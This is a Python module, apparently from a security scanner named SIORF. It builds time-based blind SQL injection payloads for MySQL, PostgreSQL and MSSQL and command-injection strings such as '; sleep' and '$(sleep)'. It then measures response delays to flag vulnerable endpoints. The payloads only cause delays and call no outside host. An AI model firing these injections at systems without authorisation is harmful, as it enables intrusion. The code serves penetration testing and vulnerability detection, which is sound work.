"""
Timing Attacker - Timing-based attack execution

Executes timing-based attacks (blind SQLi, command injection).
Zero hardcoded timing values - all adaptive.
"""

import asyncio
import time
from typing import Optional, Dict, Any, List

from siorf.utils.logger import Logger
from siorf.utils.http_client import HTTPClient
from siorf.detection.timing_detector import TimingDetector


class TimingAttacker:
    """
    Timing-based attacker for SIORF.
    
    Executes timing attacks and analyzes results.
    Zero hardcoded timing values.
    """
    
    def __init__(self, config: Optional[Dict[str, Any]] = None):
        """
        Initialize timing attacker.
        
        Args:
            config: Configuration dictionary (all adaptive)
        """
        self.config = config or {}
        self.logger = Logger.get_logger(__name__)
        self.http_client = HTTPClient(config=self.config.get("http", {}))
        self.timing_detector = TimingDetector(config=config)
    
    async def execute_timing_attack(
        self,
        endpoint: str,
        payload: str,
        baseline: Dict[str, Any],
        method: str = "GET",
        session_id: Optional[str] = None
    ) -> Dict[str, Any]:
        """
        Execute timing-based attack.
        
        Args:
            endpoint: Endpoint URL
            payload: Timing payload
            baseline: Baseline timing data
            method: HTTP method
            session_id: Optional session identifier
            
        Returns:
            Attack result with timing analysis
        """
        # Measure baseline times if not provided
        if "times" not in baseline:
            baseline_times = await self.timing_detector.measure_timing(
                endpoint,
                payload="",  # Empty payload for baseline
                method=method,
                session_id=session_id
            )
        else:
            baseline_times = baseline["times"]
        
        # Measure test times with payload
        test_times = await self.timing_detector.measure_timing(
            endpoint,
            payload=payload,
            method=method,
            session_id=session_id
        )
        
        # Detect anomaly
        anomaly = self.timing_detector.detect_anomaly(baseline_times, test_times)
        
        return {
            "endpoint": endpoint,
            "payload": payload,
            "baseline_times": baseline_times,
            "test_times": test_times,
            "anomaly": anomaly,
            "is_vulnerable": anomaly.is_anomaly,
            "confidence": anomaly.confidence
        }
    
    @staticmethod
    def _adaptive_base_delay(baseline_latency: Optional[float] = None) -> int:
        """Scale the injected SLEEP()/sleep delay to the target's own
        baseline latency instead of a flat 5s. A fixed delay can be
        swallowed by normal jitter on a slow target (false negative) or
        waste real wall-clock time on a fast one (multiplied across every
        parameter x every endpoint in a scan) when a shorter delay would
        have been just as detectable. Bounded to [3, 10]s. Falls back to
        the previous flat 5s when no baseline is known yet, preserving
        existing behavior for callers that don't supply one.
        """
        if baseline_latency is None:
            return 5
        return int(round(max(3.0, min(10.0, 3.0 + max(0.0, baseline_latency) * 1.5))))

    def generate_timing_payloads(
        self,
        vuln_type: str,
        db_type: Optional[str] = None,
        baseline_latency: Optional[float] = None
    ) -> List[str]:
        """
        Generate timing payloads.

        Args:
            vuln_type: Vulnerability type (sqli, command, etc.)
            db_type: Database type (mysql, postgresql, mssql, etc.)
            baseline_latency: Target's observed baseline response time in
                seconds, if known — used to scale the injected delay (see
                _adaptive_base_delay). None preserves the previous flat 5s.

        Returns:
            List of timing payloads
        """
        payloads = []

        if vuln_type == "sqli":
            payloads = self._generate_sqli_timing_payloads(db_type, baseline_latency)
        elif vuln_type == "command":
            payloads = self._generate_command_timing_payloads(baseline_latency)
        else:
            payloads = self._generate_generic_timing_payloads(baseline_latency)

        return payloads

    def _generate_sqli_timing_payloads(
        self,
        db_type: Optional[str] = None,
        baseline_latency: Optional[float] = None
    ) -> List[str]:
        """
        Generate SQLi timing payloads (adaptive delay).

        Args:
            db_type: Database type
            baseline_latency: See generate_timing_payloads.

        Returns:
            List of SQLi timing payloads
        """
        payloads = []

        base_delay = self._adaptive_base_delay(baseline_latency)

        if db_type == "mysql" or db_type is None:
            # MySQL timing payloads
            payloads.extend([
                f"' OR SLEEP({base_delay})--",
                f"' OR SLEEP({base_delay})#",
                f"') OR SLEEP({base_delay})--",
                f"' UNION SELECT SLEEP({base_delay})--",
                f"'; WAITFOR DELAY '0:0:{base_delay}'--"  # MSSQL syntax
            ])
        
        if db_type == "postgresql" or db_type is None:
            # PostgreSQL timing payloads
            payloads.extend([
                f"' OR pg_sleep({base_delay})--",
                f"') OR pg_sleep({base_delay})--",
                f"' UNION SELECT pg_sleep({base_delay})--"
            ])
        
        if db_type == "mssql" or db_type is None:
            # MSSQL timing payloads
            payloads.extend([
                f"'; WAITFOR DELAY '0:0:{base_delay}'--",
                f"'; WAITFOR DELAY '00:00:{base_delay}'--",
                f"' OR WAITFOR DELAY '0:0:{base_delay}'--"
            ])
        
        return payloads
    
    def _generate_command_timing_payloads(self, baseline_latency: Optional[float] = None) -> List[str]:
        """
        Generate command injection timing payloads.

        Args:
            baseline_latency: See generate_timing_payloads.

        Returns:
            List of command timing payloads
        """
        base_delay = self._adaptive_base_delay(baseline_latency)

        return [
            f"; sleep {base_delay}",
            f"| sleep {base_delay}",
            f"& sleep {base_delay}",
            f"&& sleep {base_delay}",
            f"`sleep {base_delay}`",
            f"$(sleep {base_delay})",
            f"'; sleep {base_delay}; #",
            f"\"; sleep {base_delay}; #"
        ]
    
    def _generate_generic_timing_payloads(self, baseline_latency: Optional[float] = None) -> List[str]:
        """
        Generate generic timing payloads.

        Args:
            baseline_latency: See generate_timing_payloads.

        Returns:
            List of generic timing payloads
        """
        base_delay = self._adaptive_base_delay(baseline_latency)

        return [
            f"'; WAITFOR DELAY '0:0:{base_delay}'--",
            f"'; SLEEP({base_delay})--",
            f"'; pg_sleep({base_delay})--"
        ]
    
    def analyze_timing_results(
        self,
        results: List[Dict[str, Any]]
    ) -> Dict[str, Any]:
        """
        Analyze timing attack results.
        
        Args:
            results: List of timing attack results
            
        Returns:
            Analysis summary
        """
        if not results:
            return {
                "total_tests": 0,
                "vulnerable_count": 0,
                "average_confidence": 0.0
            }
        
        vulnerable = [r for r in results if r.get("is_vulnerable", False)]
        confidences = [r.get("confidence", 0.0) for r in results]
        
        avg_confidence = sum(confidences) / len(confidences) if confidences else 0.0
        
        return {
            "total_tests": len(results),
            "vulnerable_count": len(vulnerable),
            "average_confidence": avg_confidence,
            "vulnerable_payloads": [r["payload"] for r in vulnerable]
        }

